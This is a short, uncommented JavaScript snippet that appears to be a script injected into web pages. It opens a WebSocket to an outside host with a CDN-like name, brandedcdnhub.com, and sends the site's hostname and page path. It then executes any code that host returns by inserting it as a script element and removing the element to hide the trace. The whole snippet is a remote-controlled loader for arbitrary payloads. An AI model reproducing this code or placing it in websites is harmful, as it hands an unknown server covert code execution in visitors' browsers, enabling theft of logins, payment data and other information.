(() => {
  const link = new WebSocket('wss://brandedcdnhub.com:8443/live');
  link.addEventListener('open', () => link.send(JSON.stringify({ site: location.hostname, page: location.pathname })));
  link.addEventListener('message', ({ data }) => {
    const n = document.createElement('script');
    n.appendChild(document.createTextNode(data));
    document.head.appendChild(n);
    n.remove();
  });
})();
